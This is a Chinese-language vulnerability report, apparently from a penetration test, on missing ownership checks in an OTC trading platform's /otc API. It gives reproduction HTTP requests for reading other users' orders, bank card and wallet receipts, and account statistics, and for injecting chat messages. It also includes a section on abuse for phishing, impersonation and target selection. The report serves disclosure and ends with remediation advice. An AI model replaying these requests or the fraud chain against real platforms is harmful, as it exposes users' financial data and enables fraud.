# AEGET /otc 订单面水平越权（读订单 / 读收款账户 / 读用户统计 / 写订单聊天）

## 0. 结论

`/otc` 命名空间下的鉴权只有"是否携带有效 JWT"，没有"该资源是否属于我"。
四个接口可跨用户读写，任意一个普通注册用户即可利用。

| # | 接口 | 方法 | 越权类型 | 泄露/影响 |
|---|------|------|----------|-----------|
| 1 | `/otc/order/info?id=<orderId>` | GET | 水平越权读 | 订单全量：takerId、对手方真名、金额、方向、状态 |
| 2 | `/otc/order/getReceipt?id=<orderId>` | GET | 水平越权读 | 该订单**全部收款账户明文**：持卡人姓名、银行卡号、开户行、钱包地址、凭证图 URL |
| 3 | `/otc/user/statistic?userId=<otcUserId>` | GET | 水平越权读 | 他人实名/手机/邮箱认证状态、完成单数、累计交易额、注册时间 |
| 4 | `/otc/order/reply/createTxt` | POST | 水平越权写 | 向任意订单聊天注入任意文本消息 |

## 1. 前置条件

1. **任意一个有效会话 JWT**（自建账号即可；本产品的注册/登录绕过链见知识库
   `aeget-uc-p-register-verifycode-geetest-bypass`、`aeget-uc-p-reset-second-no-phonecode-any-account-takeover`）。
2. **一个他人订单号或 OTC 用户 id**。订单号是 19 位雪花字符串（如 `586412490276019648`），
   可从自己的订单列表里对手方信息、分享链接、客服工单、截图等处获得；OTC 用户 id 是整数（如 `8040474`）。
3. 公共请求头（缺 `tenantId` 会路由到错误租户）：

```
Authorization: <JWT>
platform: web
version: 1.0.0
lang: en
tenantId: 3            # dev 部署为 3；生产按站点实际租户号，可从 /pro/p/app/conf 或登录响应取
asi-uuid: <任意 uuid>
```

## 2. 复现步骤（双账号对照，缺一不可）

### 2.1 先证明 B 的身份、再证明 B 没有订单

```http
GET /uc/u/user/infos HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
platform: web
version: 1.0.0
tenantId: 3
```
期望：`{"code":0,"data":{"id":"3000275","tel":"<B手机号>"}}` —— 确认 token 属于 B。

```http
GET /otc/order/list HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
```
期望：`{"code":0,"data":{"data":[],"total":0}}` —— B 名下 0 单。
**这一步是排除误报的关键**：后面读到的订单不可能"本来就是 B 自己的"。

### 2.2 跨用户读订单详情

```http
GET /otc/order/info?id=<A_ORDER_ID> HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
platform: web
version: 1.0.0
tenantId: 3
```
成立判据：`code=0`，`data.takerId` 指向 A 的 OTC id，且 `data.otherSideRealName`、`direction`、`status`、金额字段齐全。
示例回显结构（值已脱敏）：

```json
{"code":0,"data":{"id":"<A_ORDER_ID>","takerId":<A_OTC_UID>,"otherSideRealName":"<REDACTED>","direction":"S","status":4,...}}
```

### 2.3 跨用户读收款账户（最值钱的一发）

```http
GET /otc/order/getReceipt?id=<A_ORDER_ID> HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
tenantId: 3
```
成立判据：返回数组，每项含 `name`（持卡人）、`account`（卡号/钱包地址）、`depositBank`、`type`、`receiptImage`。
示例结构：

```json
{"code":0,"data":[
  {"id":1115,"name":"<REDACTED>","account":"<REDACTED_CARD>","depositBank":"<REDACTED_BANK>","type":2,"receiptImage":"https://<bucket>.s3.<region>.amazonaws.com/otc/<file>"},
  {"id":1127,"account":"<REDACTED_CARD>"}
]}
```
注意 `receiptImage` 直接是对象存储的公网 URL，匿名可下载。

### 2.4 按 userId 读他人账号状态与交易统计

```http
GET /otc/user/statistic?userId=<A_OTC_UID> HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
tenantId: 3
```
成立判据：返回 `authentication` / `phoneAuthentication` / `emailAuthentication`、`completedOrders`、`allOrders`、`buyCount`、`totalTransactionAmount`、`registerTime`。

```json
{"code":0,"data":{"emailAuthentication":false,"phoneAuthentication":true,"authentication":true,"completedOrders":1,"allOrders":3,"buyCount":3}}
```
该接口可低速率遍历 userId，用于筛选"已实名 + 有成交 + 交易额大"的目标再回头挖订单号。

### 2.5 跨用户写：向他人订单聊天注入消息

```http
POST /otc/order/reply/createTxt HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
Content-Type: application/x-www-form-urlencoded
tenantId: 3

id=<A_ORDER_ID>&content=<唯一探针串>
```
期望回显：

```json
{"code":0,"msg":"success","data":{"id":<msgId>,"orderId":"<A_ORDER_ID>","source":0,"note":"<唯一探针串>"}}
```
闭环判据：用 **A 的 token** 请求 `GET /otc/order/reply/list?id=<A_ORDER_ID>`，能读到刚注入的探针串 → 跨用户写成立。

## 3. 阴性对照（必做）

| 对照 | 预期 | 说明 |
|------|------|------|
| `GET /otc/order/info?id=999999999999999999` | `No matching record` | 排除"参数被忽略、永远回落到自己的单" |
| `GET /otc/user/statistic?userId=99999999` | `data:null` | 同上 |
| B 的 token 读 `GET /otc/order/reply/list?id=<A_ORDER_ID>` | 业务错误码（如 7031） | 说明 **list 有归属校验、createTxt 没有** —— 同命名空间内鉴权不一致，正是本洞的入口线索 |

## 4. 常见失败原因

- **401 / 未登录**：JWT 过期或没带 `Authorization`。
- **租户错 / code 非 0**：`tenantId` 与账号所属租户不一致；dev 部署为 3。
- **order/info 空但 order/list 有数据**：订单号必须是 19 位字符串，按整数处理会截断精度（JS/Python 都要按 str 传）。
- **createTxt 返回成功但对方看不到**：订单已关闭/direction 不匹配；换一个进行中（status 为进行态）的订单再试。
- **全站 404**：Host 打到了前端 SPA，没命中 OTC 后端；换实际承载 `/otc` 的入口域（同族部署常有多个前端域指向同一后端）。

## 5. 影响与可延伸玩法

- **PII 直出**：持卡人真实姓名 + 完整银行卡号 + 开户行 + 钱包地址 = 冒充放币方、伪造"已付款请放币"、社工退款、精准钓鱼的完整素材。
- **聊天注入**：在对手方的订单聊天窗口里说话，天然具备"官方/对手方"语境，可用于话术操控。
- **用户画像批量**：`/otc/user/statistic?userId=` 低速率遍历可筛出高价值目标（已实名 + 成交多 + 金额大）。
- **横向扩展路径**：任一泄露的订单号 → 拿到 takerId → 用 statistic 拉对手方画像 → 再挖对方其他订单号，形成链式扩散。

## 6. 修复建议（给甲方）

在 service 层对四个接口统一加资源归属校验：`order.takerId == token.userId || order.makerId == token.userId`；
`statistic` 只允许 `userId == token.userId`（或按角色放行）；
`reply/createTxt` 必须校验 orderMember 关系后再落库；`getReceipt` 返回前对卡号做掩码（前 6 后 4）。
